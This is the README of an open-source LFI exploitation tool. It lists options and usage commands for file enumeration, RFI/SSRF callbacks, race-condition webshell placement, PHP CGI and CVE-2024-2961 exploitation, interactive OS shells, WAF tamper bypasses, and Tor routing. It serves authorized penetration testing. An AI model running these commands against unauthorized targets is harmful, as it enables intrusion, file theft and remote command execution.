This project is licensed under the GNU General Public License v2.0 (GPLv2).
See the 'LICENSE.txt' file for details.

Current version: `v3.0#beta.19`, For the changelog, please see `ChangeLog.md`.

<div align="center">

# bttealfi
![](data/img/logo.png)

</div>

bttealfi is an open-source penetration testing tool that can automatically detect and exploit LFI vulnerabilities. It offers a wide range of parameters and uses content-based detection techniques to try to uncover potential weaknesses.

If a penetration tester is highly familiar with LFI vulnerabilities, they can leverage CVE-2024-4577 to enumerate files (in cases where RCE is blocked by a WAF), or if they have SQL injection-to-LFI access, this tool can save time on enumerating or downloading files, thereby further exposing target information and weaknesses.

# Screenshots
![](data/img/bttealfi_screenshot.png)

# Installation

`git clone https://github.com/BTtea/BTteaLFI.git`

Only supports Python 3.x versions

# Usage

```
$ python bttealfi.py -h

     / ┳┓┏┳┓     ┓ ┏┓┳  v3.0#beta.19
    /  ┣┫ ┃ ╋┏┓┏┓┃ ┣ ┃
 . /   ┻┛ ┻ ┗┗ ┗┻┗┛┻ ┻  https://github.com/BTtea/BTteaLFI

optional arguments:
  -h, --help            show this help message and exit
  -p PARAM              Specify parameters
  --skip PARAM          skip parameters

Target:
  -u URL, --url URL     input URL
  -r REQUESTFILE        Load HTTP request from a file (e.g. saved from Burp Suite)
  --data DATA           POST data
  --force-ssl           Force usage of SSL/HTTPS for requests (useful with -r)

General:
  --version             Show program's version number and exits
  -v DEBUG_LEVEL        debug information

Request:
  --method METHOD       Method
  --cookie COOKIE       cookie session
  -H HEADER, --header HEADER
                        headers
  --random-agent        Use randomly selected HTTP User-Agent header value
  --tamper TAMPER       tamper file
  --timeout Number      Time to wait for the web page response, default is 5 seconds (30 when using proxy)
  --retries Number      Number of retries on connection failure, default is 5
  --proxy PROXY         Use a proxy (e.g. --proxy "http://127.0.0.1:8080"
                        or --proxy "socks5://127.0.0.1:9050")
  --proxy-cred CRED     Proxy authentication credentials (username:password)
  --proxy-file FILE     Load proxy list from file for round-robin rotation
  --tor                 Use Tor anonymity network (default: SOCKS5 127.0.0.1:9050)
  --tor-port PORT       Set Tor proxy port (default: 9050)
  --tor-type TYPE       Set Tor proxy type: SOCKS4, SOCKS5, HTTP (default: SOCKS5)
  --check-tor           Check that Tor is used properly

Testing:
  --prefix PREFIX       Specify prefix
  --suffix SUFFIX       Specify suffix
  --technique TECHNIQUE
                        Specify testing techniques: AP, RP, PHP_F, ST, WRAP, RFI, SSRF, GOP, RC, SUP, PEAR, CGI
  --skip-technique TECHNIQUE
                        Skip specified testing techniques (e.g. --skip-technique AP,ST).
                        Mutually exclusive with --technique
  --php-wrap PHP_WRAP   Default test keywords for 'php://filter'
  --suffix-ext SUFFIX_EXT
                        Forced file extension appended by include() (e.g. --suffix-ext .php)
  --rc-count NUMBER     Max race condition attempts for RC/SUP techniques.
                        Default: 500
  --tmp-dir DIR         Custom temp directory for RC/SUP webshell placement
                        (e.g. --tmp-dir /tmp or --tmp-dir C:/xampp/tmp)
  --level {1,2,3}       File type detection level. Default: 1
  --backend-app {all,php,aspx,jsp}
                        Web backend technology (php, aspx, jsp). Default: all.
  --os-shell            Prompt for an interactive OS command shell via RCE
  --web-root WEB_ROOT   Web document root path for webshell upload (e.g. /var/www/html).
                        Auto-detected if omitted
  --direct-pwn          Skip webshell upload and use direct command execution mode (CVE-2024-2961)
  --lfi-shell           Prompt for an interactive LFI shell
  --move Number         Number of path traversal levels, default is 8
  --path-depth Number   Traversal range for testing LFI path depth, default is 0
  --st-range MAX-MIN    Suffix truncation test range (e.g. 4096-3900).
                        Default: 4096-4000 for Linux, 256-100 for Windows
  --phpinfo URL         URL of a phpinfo() page on the target for race
                        condition attacks (e.g. http://target/info.php)
  --phpinfo-req FILE    Load raw HTTP request file for phpinfo (Burp Suite
                        style). Use when phpinfo requires POST parameters
                        or custom headers
  --callback-host HOST  Your IP/hostname reachable from the target for
                        out-of-band RFI/SSRF detection (e.g. 192.168.1.100)
  --callback-port PORT  Fixed port for the SSRF callback listener.
                        Default: random port in 49152-65535
  --callback-timeout SECONDS
                        Seconds to wait for RFI/SSRF callback. Default: 5
  --skip-xss            Skip XSS payload testing
  --test-skip Prompt    Skip payload tests for the specified prompt.

Detection:
  --detect-prefix DETECT_PREFIX
                        Context prefix for LFI file output
  --detect-suffix DETECT_SUFFIX
                        Context suffix for LFI file output
  --dump                Convert text output into a download

Output / Session:
  --batch               Never ask for user input, use the default behavior
  --answer ANSWER       Set predefined answers (e.g. "quit=N,follow=N")
  --flush-session       Flush all session files for current domain
  --flush-current-session
                        Flush the session file for the current URL path and parameters only
  --fresh-queries       Run scan without loading or saving session data

Miscellaneous:
  --os OS type          Specify the backend operating system
```

* Basic parameters: mark the injection point with '*'

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch`

  * POST

    `python bttealfi.py -u "http://target/vuln.php" --data "page=*" --batch`
  
  * JSON

    `python bttealfi.py -u "http://target/vuln.php" --data '{"page":"*"}' --batch`

* Clear all session records for the target domain

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch --flush-session`

* Clear only the session record for the current URL path and parameters

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch --flush-current-session`

* Run a scan without loading or saving session data (like sqlmap's `--fresh-queries`)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch --fresh-queries`

* You can add the `-v` parameter to set the verbosity level of messages [0-6]

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3`

* You can use the `--move` parameter to set the path traversal depth, default is 8

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --move 8`

  If you already know the path depth and don’t want to traverse, use `--path-depth`. All techniques (RC, SUP, ST, PEAR, os-shell) will apply this depth automatically

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --path-depth 3`

* You can use `--test-skip` to skip testing certain payloads based on the messages, for example if the info contains `passwd` or `relative path access`

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --test-skip "passwd,relative path access"`

* You can customize the payload by adding a prefix and/or suffix

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --prefix "test/" --suffix "%00"`

* If the target has a WAF or filters, you can use the `--tamper` parameter to apply predefined bypass scripts. You can also write your own scripts for the tool to use. To bypass multiple rules, separate scripts with commas (FIFO order is applied)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --tamper dotslashobfuscate,base64encode`

* When you successfully exploit the target and list payloads, use `--lfi-shell` to easily enumerate files on the target system

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --lfi-shell`

  If the target’s response contains too much extra information, affecting the retrieved file content, use `--detect-prefix` and `--detect-suffix` to specify the content range to capture

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --lfi-shell --detect-prefix "content prefix" --detect-suffix "content suffix"`

  If you don’t need to display content, or you just want to download some binary files, use `--dump` to automatically save the retrieved files locally

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --lfi-shell --dump`

* Load a raw HTTP request file saved from Burp Suite

  `python bttealfi.py -r request.txt --batch`

  * Force HTTPS when the request file doesn't specify it

    `python bttealfi.py -r request.txt --force-ssl --batch`

* Specify testing techniques

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique RFI,SSRF --callback-host 192.168.1.100 --batch`

* Skip specific testing techniques (mutually exclusive with `--technique`)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --skip-technique AP,ST --batch`

* Adjust RFI/SSRF callback wait time (default: 5 seconds)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique RFI,SSRF --callback-host 192.168.1.100 --callback-timeout 10 --batch`

* Test suffix truncation with a custom range

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique ST --st-range 4096-3900 --batch`

* Test PHP wrappers only

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique WRAP --batch`

* Race condition attacks (requires a phpinfo page)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique RC --batch`

* Session upload progress race condition (works without `--phpinfo`)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique SUP --batch`

  With phpinfo for auto-detecting session settings:

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique SUP --batch`

* When phpinfo requires POST parameters or custom headers (Burp Suite raw request file)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo-req phpinfo.req --technique RC --batch`

* Adjust max race attempts for RC/SUP techniques

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique RC --rc-count 500 --batch`

* Exploit pearcmd.php (requires PHP Docker with register_argc_argv=On)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique PEAR --batch`

  config-create method requires no outbound connection; install method needs `--callback-host`:

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique PEAR --callback-host 192.168.1.100 --batch`

* Test PHP CGI argument injection (CVE-2012-1823 / CVE-2024-4577)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique CGI --batch`

* Interactive OS command shell via RCE

  `python bttealfi.py -u "http://target/vuln.php?page=*" --os-shell --batch`

  Specify the web document root path for webshell upload:

  `python bttealfi.py -u "http://target/vuln.php?page=*" --os-shell --web-root /var/www/html --batch`

* Skip webshell upload and use direct command execution mode (CVE-2024-2961)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --os-shell --direct-pwn --batch`

* Route traffic through a proxy (HTTP/SOCKS4/SOCKS5, compatible with Burp Suite)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --proxy "http://127.0.0.1:8080" --batch`

  With proxy authentication:

  `python bttealfi.py -u "http://target/vuln.php?page=*" --proxy "http://proxy:8080" --proxy-cred "user:pass" --batch`

  Round-robin rotation from a proxy list file:

  `python bttealfi.py -u "http://target/vuln.php?page=*" --proxy-file proxies.txt --batch`

* Route traffic through the Tor anonymity network

  `python bttealfi.py -u "http://target/vuln.php?page=*" --tor --check-tor --batch`

  Custom Tor port and proxy type:

  `python bttealfi.py -u "http://target/vuln.php?page=*" --tor --tor-port 9150 --tor-type SOCKS5 --batch`

* Specify a custom temp directory for RC/SUP webshell placement

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique RC --tmp-dir /tmp --batch`

# Some demo screenshots
#### Using debug parameters
![](data/img/debug.png)

#### Custom prefixes and suffixes
![](data/img/prefix_suffix.png)

#### Use the `--lfi-shell` parameter to quickly traverse file contents
![](data/img/lfi_shell.png)

#### Use `--detect-prefix` to define a prefix to limit captured content, and use `--dump` to save the retrieved content locally (without displaying it). Additionally, use `--answer` to specify the chosen response when a prompt appears.
![](data/img/lfi_shell_detect_prefix_dump_answer.png)

# Notes
sqlmap is truly a perfect and outstanding tool, making my penetration testing work convenient and fast. However, there isn’t a fully automated tool for LFI that I find really practical. I also grew tired of having to redesign exploitation scripts every time I discovered an LFI vulnerability. Therefore, I developed this project based on my own experience and by referencing sqlmap’s operational mechanisms. Every time I complete a feature, I increasingly appreciate how truly powerful and outstanding sqlmap is.

~~That said, this project has not fully met my expectations. There are many advanced features I want to implement but haven’t yet, mostly due to my limited programming experience, which makes maintaining the code difficult. In fact, I was preparing for a fourth refactoring of this project 😉~~

Since 2026/12/08, Claude Opus 4.6 has been assisting with maintenance, and the project’s maintenance and development have made tremendous progress.


# Future Development Goals
* ~~Refactor the code and optimize modularizable functions as well as verbose implementations~~ ✅ v3.0#beta.01
* ~~Introduce 4096 (Linux) and 256 (Windows) suffix truncation testing techniques~~ ✅ v3.0#beta.03
* ~~Added RFI and SSRF testing techniques~~ ✅ v3.0#beta.03
* ~~Added detection techniques for various wrappers~~ ✅ v3.0#beta.03
* ~~Add a new parameter `-r`~~ ✅ v3.0#beta.03
* ~~Add a new parameter `--phpinfo`~~ ✅ v3.0#beta.04
* ~~Add a key parameter `--os-shell`~~ ✅ v3.0#beta.05
* ~~Extensions of the `--os-shell` feature~~ ✅ v3.0#beta.06:
  * ~~Exploit RCE for all detected techniques~~ ✅ v3.0#beta.05
  * ~~Detect and exploit pearcmd.php~~ ✅ v3.0#beta.05
  * ~~Detect and exploit CVE-2012-1823~~ ✅ v3.0#beta.05
  * ~~Detect and exploit CVE-2024-4577~~ ✅ v3.0#beta.05
  * ~~Detect and exploit CVE-2024-2961~~ ✅ v3.0#beta.06 (full heap exploitation with three-tier strategy)
  * ~~Exploit phpinfo.php through race conditions~~ ✅ v3.0#beta.04
  * ~~Exploit Session Upload Progress via race conditions~~ ✅ v3.0#beta.04
* ~~Split `os_shell.py` into modular `lib/os_shell/` package~~ ✅ v3.0#beta.17
* ~~Create connection abstraction (`lib/connection.py`) for future proxy/Tor support~~ ✅ v3.0#beta.17
* ~~Multi-function RCE fallback (`disable_functions` bypass)~~ ✅ v3.0#beta.16
* ~~Add proxy support (`--proxy`, `--proxy-cred`, `--proxy-file`)~~ ✅ v3.0#beta.18
* ~~Add Tor support (`--tor`, `--tor-port`, `--tor-type`, `--check-tor`)~~ ✅ v3.0#beta.18


# Acknowledgements
* Thanks to `onefiresticks` for guidance on code architecture design.
* Thanks to `fzwww` for helping optimize parts of the source code.

* Thanks to `r888800009` for guidance and suggestions on modularization during the fourth refactor.
